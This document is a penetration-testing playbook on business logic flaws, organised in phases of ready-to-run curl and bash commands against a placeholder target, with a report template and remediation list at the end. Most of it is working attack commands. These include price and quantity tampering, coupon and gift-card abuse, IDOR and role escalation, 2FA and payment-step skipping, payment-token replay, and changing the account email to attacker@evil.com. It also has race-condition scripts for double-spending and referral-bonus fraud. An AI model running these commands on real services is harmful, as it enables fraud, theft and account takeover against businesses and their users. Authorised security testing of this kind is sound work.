# Business Logic Flaws

## Overview
Business logic vulnerabilities arise from flawed assumptions in application design rather than technical coding errors. These flaws allow attackers to abuse legitimate functionality in unintended ways — manipulating prices, bypassing payment flows, reusing single-use tokens, escalating privileges, or exploiting trust relationships between application components. Because they are logic-level, they are rarely caught by automated scanners and require manual analysis of application workflows. This playbook covers systematic identification and exploitation of common business logic flaw categories.

## Prerequisites

```bash
# Tools and setup needed
curl --version
ffuf -V
httpx -version
python3 --version
pip install requests
mitmproxy --version  # for intercepting and modifying requests
nuclei -version
```

---

## Phase 1: Map Application Workflow

```bash
# Understand the full application flow before testing

# Crawl and map endpoints
echo "https://TARGET" | httpx -silent -paths \
  /,/login,/register,/cart,/checkout,/payment,/api/products,/api/cart,/api/orders,/api/user,/api/admin,/account,/profile,/settings,/apply-coupon,/gift-card,/transfer,/withdraw \
  -mc 200,301,302,401,403 | tee /workspace/output/TARGET_biz_endpoints.txt

# Map the purchase flow step by step
echo "=== PURCHASE FLOW ===" > /workspace/output/TARGET_biz_workflow.txt
echo "1. Browse products" >> /workspace/output/TARGET_biz_workflow.txt
curl -s "https://TARGET/api/products" | python3 -m json.tool | head -30 | tee -a /workspace/output/TARGET_biz_workflow.txt

echo "2. Add to cart" >> /workspace/output/TARGET_biz_workflow.txt
curl -s -X POST "https://TARGET/api/cart/add" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"product_id":"1","quantity":1}' | tee -a /workspace/output/TARGET_biz_workflow.txt

echo "3. View cart" >> /workspace/output/TARGET_biz_workflow.txt
curl -s "https://TARGET/api/cart" -H "Cookie: session=SESSIONTOKEN" | \
  python3 -m json.tool | tee -a /workspace/output/TARGET_biz_workflow.txt

echo "4. Apply coupon" >> /workspace/output/TARGET_biz_workflow.txt
curl -s -X POST "https://TARGET/api/cart/coupon" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"code":"TESTCODE"}' | tee -a /workspace/output/TARGET_biz_workflow.txt

echo "5. Checkout" >> /workspace/output/TARGET_biz_workflow.txt
curl -s -X POST "https://TARGET/api/checkout" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"payment_method":"card"}' | tee -a /workspace/output/TARGET_biz_workflow.txt
```

---

## Phase 2: Price Manipulation & Negative Quantity Attacks

```bash
# Test if client-supplied prices are trusted by the server

# Intercept add-to-cart and modify price
curl -s -X POST "https://TARGET/api/cart/add" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"product_id":"1","quantity":1,"price":0.01}' | \
  tee /workspace/output/TARGET_biz_price_manip.txt

# Modify price at checkout
curl -s -X POST "https://TARGET/api/checkout" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"items":[{"id":"1","price":0.01,"quantity":1}],"total":0.01}' | \
  tee -a /workspace/output/TARGET_biz_price_manip.txt

# Negative quantity — causes refund or negative total
curl -s -X POST "https://TARGET/api/cart/add" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"product_id":"1","quantity":-1}' | \
  tee -a /workspace/output/TARGET_biz_price_manip.txt

# Negative price with positive quantity
curl -s -X POST "https://TARGET/api/cart/add" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"product_id":"1","quantity":1,"price":-100}' | \
  tee -a /workspace/output/TARGET_biz_price_manip.txt

# Zero quantity or fractional quantity
curl -s -X POST "https://TARGET/api/cart/add" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"product_id":"1","quantity":0.001}' | \
  tee -a /workspace/output/TARGET_biz_price_manip.txt

# Integer overflow — extremely large quantity
curl -s -X POST "https://TARGET/api/cart/add" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"product_id":"1","quantity":999999999999}' | \
  tee -a /workspace/output/TARGET_biz_price_manip.txt

# Verify cart total after manipulation
curl -s "https://TARGET/api/cart" -H "Cookie: session=SESSIONTOKEN" | \
  python3 -c "
import sys, json
data = json.load(sys.stdin)
total = data.get('total', 0)
print(f'Cart total: {total}')
if total <= 0:
    print('VULNERABLE: Negative or zero cart total achieved')
" | tee -a /workspace/output/TARGET_biz_price_manip.txt
```

---

## Phase 3: Coupon & Discount Abuse

```bash
# Test coupon reuse (apply same coupon multiple times)
for i in $(seq 1 5); do
  curl -s -X POST "https://TARGET/api/cart/coupon" \
    -H "Cookie: session=SESSIONTOKEN" \
    -H "Content-Type: application/json" \
    -d '{"code":"SAVE20"}' | \
    python3 -c "import sys,json; d=json.load(sys.stdin); print(f'Attempt $i: discount={d.get(\"discount\",\"N/A\")}, total={d.get(\"total\",\"N/A\")}')"
done | tee /workspace/output/TARGET_biz_coupon_reuse.txt

# Stack multiple different coupons
COUPONS=("SAVE10" "WELCOME" "FIRST20" "HOLIDAY" "VIP50")
for code in "${COUPONS[@]}"; do
  curl -s -X POST "https://TARGET/api/cart/coupon" \
    -H "Cookie: session=SESSIONTOKEN" \
    -H "Content-Type: application/json" \
    -d "{\"code\":\"$code\"}" | tee -a /workspace/output/TARGET_biz_coupon_stack.txt
done

# Apply coupon after checkout has started (timing issue)
curl -s -X POST "https://TARGET/api/checkout/initiate" \
  -H "Cookie: session=SESSIONTOKEN" -H "Content-Type: application/json" -d '{}'
curl -s -X POST "https://TARGET/api/cart/coupon" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"code":"SAVE20"}' | tee -a /workspace/output/TARGET_biz_coupon_stack.txt

# Gift card balance manipulation
# Purchase gift card then use it to pay more than its value
curl -s -X POST "https://TARGET/api/gift-card/redeem" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"code":"GIFTCARD123","amount":99999}' | \
  tee /workspace/output/TARGET_biz_giftcard.txt

# Apply expired or invalid coupons with modified date
curl -s -X POST "https://TARGET/api/cart/coupon" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"code":"EXPIRED2023","valid_until":"2099-12-31"}' | \
  tee -a /workspace/output/TARGET_biz_coupon_stack.txt
```

---

## Phase 4: Authentication & Role Escalation

```bash
# Test horizontal privilege escalation (access other user's resources)
# Change user ID in requests
for uid in 1 2 3 100 999 0; do
  curl -s "https://TARGET/api/user/$uid/profile" \
    -H "Cookie: session=SESSIONTOKEN" | \
    python3 -c "import sys,json; d=json.load(sys.stdin); print(f'UID $uid: {json.dumps(d)[:200]}')"
done | tee /workspace/output/TARGET_biz_idor.txt

# Vertical privilege escalation — modify role in profile update
curl -s -X PUT "https://TARGET/api/user/profile" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"name":"test","role":"admin"}' | \
  tee /workspace/output/TARGET_biz_role_escalation.txt

curl -s -X PUT "https://TARGET/api/user/profile" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"name":"test","is_admin":true,"user_type":"administrator"}' | \
  tee -a /workspace/output/TARGET_biz_role_escalation.txt

# Access admin endpoints with regular user cookie
for admin_path in /admin /api/admin/users /api/admin/settings /api/admin/dashboard /management /internal; do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" "https://TARGET$admin_path" \
    -H "Cookie: session=SESSIONTOKEN")
  echo "$admin_path -> $STATUS" | tee -a /workspace/output/TARGET_biz_role_escalation.txt
done

# Test 2FA bypass by skipping the verification step
# Complete login step 1, then jump directly to authenticated endpoint
curl -s -X POST "https://TARGET/api/login" \
  -H "Content-Type: application/json" \
  -d '{"email":"user@test.com","password":"password123"}' \
  -c /tmp/cookies.txt
# Skip 2FA verification and try accessing dashboard directly
curl -s "https://TARGET/api/dashboard" -b /tmp/cookies.txt | \
  tee /workspace/output/TARGET_biz_2fa_bypass.txt
```

---

## Phase 5: Workflow Bypass & Step Skipping

```bash
# Skip payment step in multi-step checkout

# Step 1: Add items to cart
curl -s -X POST "https://TARGET/api/cart/add" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"product_id":"1","quantity":1}'

# Skip step 2 (payment) and go directly to order confirmation
curl -s -X POST "https://TARGET/api/order/confirm" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"cart_id":"CART_ID"}' | \
  tee /workspace/output/TARGET_biz_step_skip.txt

# Replay a successful payment token for a different order
curl -s -X POST "https://TARGET/api/checkout/complete" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"payment_token":"PREVIOUS_VALID_TOKEN","order_id":"NEW_ORDER_ID"}' | \
  tee -a /workspace/output/TARGET_biz_step_skip.txt

# Modify order after payment (change shipping address to redirect delivery)
curl -s -X PUT "https://TARGET/api/order/ORD123/address" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"address":"attacker-address","city":"AttackCity"}' | \
  tee -a /workspace/output/TARGET_biz_step_skip.txt

# Cancel order after receiving (return fraud)
curl -s -X POST "https://TARGET/api/order/ORD123/cancel" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"reason":"not_received"}' | \
  tee -a /workspace/output/TARGET_biz_step_skip.txt

# Change email/password without current password verification
curl -s -X PUT "https://TARGET/api/user/email" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"new_email":"attacker@evil.com"}' | \
  tee /workspace/output/TARGET_biz_acct_takeover.txt
```

---

## Phase 6: Race Conditions in Transactions

```bash
# Double-spend via concurrent withdrawal/transfer
# Create a wallet with $100 and try to withdraw $100 twice simultaneously

seq 1 20 | xargs -P 20 -I {} curl -s -X POST "https://TARGET/api/wallet/withdraw" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"amount":100}' \
  -w "%{http_code}\n" 2>/dev/null | sort | uniq -c | \
  tee /workspace/output/TARGET_biz_race_withdraw.txt

# Simultaneous coupon redemption
seq 1 20 | xargs -P 20 -I {} curl -s -X POST "https://TARGET/api/cart/coupon" \
  -H "Cookie: session=SESSIONTOKEN" \
  -H "Content-Type: application/json" \
  -d '{"code":"ONETIME50"}' \
  -w "%{http_code}\n" 2>/dev/null | sort | uniq -c | \
  tee /workspace/output/TARGET_biz_race_coupon.txt

# Check final balance
curl -s "https://TARGET/api/wallet/balance" \
  -H "Cookie: session=SESSIONTOKEN" | \
  python3 -c "
import sys, json
data = json.load(sys.stdin)
balance = data.get('balance', 'unknown')
print(f'Balance after race: {balance}')
if isinstance(balance, (int,float)) and balance < 0:
    print('VULNERABLE: Balance went negative — double-spend confirmed')
" | tee -a /workspace/output/TARGET_biz_race_withdraw.txt

# Referral/signup bonus abuse — create multiple accounts simultaneously
seq 1 10 | xargs -P 10 -I {} curl -s -X POST "https://TARGET/api/register" \
  -H "Content-Type: application/json" \
  -d '{"email":"racetest{}@test.com","password":"Test123!","referral":"BONUS100"}' \
  -w "%{http_code}\n" 2>/dev/null | tee /workspace/output/TARGET_biz_referral_abuse.txt
```

---

## Report Template

```
Target: TARGET
Assessment Date: <DATE>
Vulnerability: Business Logic Flaw
Severity: High
Category: <Price Manipulation / Coupon Abuse / Step Skip / IDOR / Race Condition>
Affected Workflow: <purchase flow / authentication / account management>
Evidence:
  - /workspace/output/TARGET_biz_price_manip.txt (price/quantity manipulation)
  - /workspace/output/TARGET_biz_coupon_reuse.txt (coupon stacking/reuse)
  - /workspace/output/TARGET_biz_step_skip.txt (payment step bypass)
  - /workspace/output/TARGET_biz_role_escalation.txt (privilege escalation)
  - /workspace/output/TARGET_biz_race_withdraw.txt (race condition in transactions)
Impact:
  - Financial loss from price manipulation or coupon abuse
  - Unauthorized access to other users' data
  - Privilege escalation to admin roles
  - Fraudulent orders without payment
Remediation:
  - Enforce server-side price calculation — never trust client-supplied prices
  - Implement idempotency keys for one-time-use tokens and coupons
  - Validate workflow state machine server-side (enforce step ordering)
  - Use database-level constraints for balance and inventory checks
  - Implement proper authorization checks on every API endpoint
  - Rate-limit sensitive operations and add anti-automation measures
```
